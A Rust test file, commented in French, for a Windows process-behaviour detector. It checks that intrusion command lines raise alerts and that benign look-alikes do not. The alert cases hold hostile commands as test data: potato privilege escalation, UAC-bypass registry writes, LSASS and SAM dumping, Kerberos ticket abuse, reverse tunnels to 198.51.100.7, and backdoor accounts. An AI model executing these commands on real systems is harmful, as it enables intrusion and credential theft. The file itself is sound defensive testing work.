//! Étapes d'intrusion reprises des techniques publiques de Decepticon, et
//! usages normaux qui leur ressemblent : les premières doivent rester vues,
//! les seconds ne doivent rien déclencher.

use nguba_behavior::agentic::Correlator;
use nguba_behavior::exploit::{evaluate_all, ProcStart, Severity};

const PS: &str = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
const CMD: &str = r"C:\Windows\System32\cmd.exe";

fn sys(x: &str) -> String {
    format!(r"C:\Windows\System32\{x}")
}

fn worst(image: &str, cmd: &str, parent: &str) -> Option<Severity> {
    let ev = ProcStart { pid: 200, image: image.into(), cmdline: cmd.into(), parent_pid: 100, parent_image: parent.into() };
    let mut all = evaluate_all(&ev);
    let more = Correlator::new().observe(&ev, 1000, &all);
    all.extend(more);
    all.iter().map(|f| f.severity).max()
}

#[test]
fn intrusion_steps_are_seen() {
    use Severity::{Critique as C, Haute as H, Moyenne as M};
    let tmp = |x: &str| format!(r"C:\Windows\Temp\{x}");
    let cases: Vec<(Severity, String, &str, String)> = vec![
        // Passage en administrateur.
        (C, tmp("GodPotato.exe"), r#"GodPotato.exe -cmd "cmd /c whoami""#, CMD.into()),
        (C, tmp("PrintSpoofer64.exe"), "PrintSpoofer64.exe -i -c cmd", CMD.into()),
        (H, tmp("winPEASx64.exe"), "winPEASx64.exe servicesinfo", CMD.into()),
        (H, tmp("SharpUp.exe"), "SharpUp.exe ModifiableServices", CMD.into()),
        (C, sys("reg.exe"), r#"reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /d "C:\x.exe" /f"#, CMD.into()),
        (C, sys("reg.exe"), r#"reg  add "HKCU\Software\Classes\mscfile\Shell\Open\command" /d C:\x.exe /f"#, CMD.into()),
        (C, PS.into(), r"powershell New-Item HKCU:\Software\Classes\ms-settings\Shell\Open\command -Force", CMD.into()),
        (C, tmp("payload.exe"), "payload.exe", sys("fodhelper.exe")),
        (C, CMD.into(), "cmd.exe", sys("eventvwr.exe")),
        (H, sys("sc.exe"), r#"sc config svc binpath= "C:\Windows\Temp\payload.exe""#, CMD.into()),
        // Commandes venues d'un autre ordinateur.
        (C, CMD.into(), r"cmd.exe /Q /c whoami 1> \\127.0.0.1\ADMIN$\__1766600000.1 2>&1", sys(r"wbem\WmiPrvSE.exe")),
        (C, CMD.into(), r"cmd.exe /Q /c echo whoami ^> \\127.0.0.1\C$\__output 2^>^&1 > C:\Windows\Temp\execute.bat", sys("services.exe")),
        (C, CMD.into(), r"cmd.exe /c echo abc > \\.\pipe\abc", sys("services.exe")),
        (H, r"C:\Windows\kXbQzTpa.exe".into(), r"C:\Windows\kXbQzTpa.exe", sys("services.exe")),
        (C, CMD.into(), r"cmd.exe /C whoami > C:\Windows\Temp\kXbQzTpa.tmp 2>&1", sys("svchost.exe")),
        (H, sys("whoami.exe"), "whoami", sys("wsmprovhost.exe")),
        (M, sys("wsmprovhost.exe"), "wsmprovhost.exe -Embedding", sys("svchost.exe")),
        // Mots de passe, outils renommés.
        (C, tmp("m.exe"), r#"m.exe "kerberos::ptt ticket.kirbi" "exit""#, CMD.into()),
        (C, tmp("n.exe"), r"n.exe --fork --write C:\Windows\Temp\out.dmp", CMD.into()),
        (C, tmp("h.exe"), r"h.exe --pid:624 --outfile:C:\Windows\Temp\l.dmp", CMD.into()),
        (C, tmp("SharpDPAPI.exe"), "SharpDPAPI.exe triage", CMD.into()),
        (C, tmp("r.exe"), "r.exe asktgt /user:a /rc4:x /ptt", CMD.into()),
        (H, sys("reg.exe"), r"reg save HKLM\SYSTEM C:\Windows\Temp\SYSTEM", CMD.into()),
        (H, sys("reg.exe"), r#"reg save "HKLM\SYSTEM" C:\s"#, CMD.into()),
        // Tunnels renommés.
        (H, tmp("c.exe"), "c.exe client 198.51.100.7:8000 R:socks", CMD.into()),
        (H, tmp("c.exe"), "c.exe client 198.51.100.7:8000 R:8080:127.0.0.1:80", CMD.into()),
        (H, tmp("agent.exe"), "agent.exe -connect 198.51.100.7:11601 -ignore-cert", CMD.into()),
        // Accès gardé.
        (H, r"C:\ProgramData\anydesk.exe".into(), r#"anydesk.exe --install "C:\ProgramData\AnyDesk" --start-with-win --silent"#, CMD.into()),
        (H, r"C:\ProgramData\AnyDesk\AnyDesk.exe".into(), "AnyDesk.exe --set-password", CMD.into()),
        (H, sys("msiexec.exe"), "msiexec /i C:\\x\\AteraAgent.msi /qn", CMD.into()),
        (M, sys("net.exe"), "net user backdoor P@ss /add", CMD.into()),
        (H, sys("net.exe"), "net localgroup administrateurs backdoor /add", CMD.into()),
        (H, PS.into(), "powershell Add-LocalGroupMember -Group Administrators -Member x", CMD.into()),
        (H, sys("reg.exe"), r"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v u /d C:\Windows\Temp\p.exe /f", CMD.into()),
    ];
    let missed: Vec<String> = cases.iter().filter(|(s, i, c, p)| worst(i, c, p) != Some(*s)).map(|(s, i, c, p)| format!("{c} : attendu {s:?}, obtenu {:?}", worst(i, c, p))).collect();
    assert!(missed.is_empty(), "{missed:#?}");
}

#[test]
fn ordinary_uses_stay_silent() {
    let cases: Vec<(String, &str, String)> = vec![
        (sys("mmc.exe"), r"mmc.exe eventvwr.msc", sys("eventvwr.exe")),
        (r"C:\Windows\ImmersiveControlPanel\SystemSettings.exe".into(), "", sys("fodhelper.exe")),
        (sys("control.exe"), "control.exe /name Microsoft.BackupAndRestore", sys("sdclt.exe")),
        (sys("reg.exe"), r"reg add HKCU\Software\Classes\.txt /d x /f", CMD.into()),
        (sys("reg.exe"), r"reg query HKCU\Software\Classes\ms-settings\Shell\Open\command", CMD.into()),
        // Logiciels qui s'inscrivent au démarrage depuis AppData\Roaming.
        (sys("reg.exe"), r"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Spotify /d C:\Users\a\AppData\Roaming\Spotify\Spotify.exe /f", r"C:\Users\a\AppData\Roaming\Spotify\Spotify.exe".into()),
        (sys("sc.exe"), r#"sc create MonService binPath= "C:\Program Files\X\x.exe""#, CMD.into()),
        (sys("sc.exe"), "sc query", CMD.into()),
        // Installation depuis la fenêtre d'AnyDesk, et son lancement ordinaire.
        (r"C:\Users\a\Downloads\AnyDesk.exe".into(), r#"AnyDesk.exe --install "C:\Program Files (x86)\AnyDesk" --start-with-win --silent"#, r"C:\Users\a\Downloads\AnyDesk.exe".into()),
        (r"C:\Program Files (x86)\AnyDesk\AnyDesk.exe".into(), "AnyDesk.exe --service", sys("services.exe")),
        (sys("msiexec.exe"), r"msiexec /i C:\x\7z.msi /qn", CMD.into()),
        (sys("net.exe"), "net user", CMD.into()),
        (sys("net.exe"), "net localgroup administrateurs", CMD.into()),
        (sys("net.exe"), r"net use Z: \\nas\films", CMD.into()),
        // net1.exe répète net.exe : pas de deuxième alerte.
        (sys("net1.exe"), "net1 user a b /add", sys("net.exe")),
        // Services et tâches ordinaires.
        (r"C:\Windows\RtkBtManServ.exe".into(), "", sys("services.exe")),
        (r"C:\Windows\PSEXESVC.exe".into(), "", sys("services.exe")),
        (r"C:\Windows\explorer.exe".into(), "", sys("userinit.exe")),
        (CMD.into(), r"cmd.exe /c C:\scripts\sauvegarde.bat > C:\Windows\Temp\sauvegarde.tmp 2>&1", sys("svchost.exe")),
        (CMD.into(), r"cmd.exe /c copy a.txt \\127.0.0.1\partage\a.txt", r"C:\Windows\explorer.exe".into()),
        // Lire ou chercher un mot n'est pas lancer l'outil.
        (sys("findstr.exe"), "findstr /s kerberos::ptt *.md", CMD.into()),
        (r"C:\Program Files\OpenSSL\openssl.exe".into(), "openssl s_client -connect example.org:443", CMD.into()),
        (r"C:\Program Files\nodejs\node.exe".into(), "node client server.js", CMD.into()),
        (r"C:\Tools\procmon.exe".into(), r"procmon.exe /openlog C:\a.dmp", CMD.into()),
        (sys("reg.exe"), r"reg save HKCU\Software\X C:\x.hiv", CMD.into()),
    ];
    let noisy: Vec<String> = cases.iter().filter(|(i, c, p)| worst(i, c, p).is_some()).map(|(i, c, p)| format!("{i} {c} : {:?}", worst(i, c, p))).collect();
    assert!(noisy.is_empty(), "{noisy:#?}");
}
